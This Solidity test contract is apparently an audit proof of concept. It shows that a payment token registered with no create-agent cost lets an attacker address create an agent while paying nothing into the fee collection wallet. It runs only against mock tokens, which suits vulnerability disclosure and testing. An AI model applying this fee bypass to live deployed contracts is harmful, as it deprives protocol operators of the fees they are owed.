// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Owner registers a payment token but never sets a create-agent cost for it.
        // paymentAddressEnableMp[token] == true, paymentOpCostMp[token][CREATE_AGENT_OP] == 0.
        MockERC20 zeroCostToken = new MockERC20();
        blueprint.addPaymentAddress(address(zeroCostToken));

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attacker funds themselves with the registered token and approves the protocol.
        zeroCostToken.mint(attacker, 100e18);
        vm.prank(attacker);
        zeroCostToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("zero-cost-token-project");

        vm.prank(attacker);
        bool success;
        try blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "https://example.com",
            address(zeroCostToken)
        ) returns (bytes32) {
            success = true;
        } catch {
            success = false;
        }

        // Harmful outcome: registered token with default-zero cost lets the attacker
        // create an agent while paying nothing to the fee collection wallet.
        assertTrue(success, "zero-cost registered token rejected");
        assertEq(
            zeroCostToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "fee wallet unexpectedly received payment"
        );
    }
}

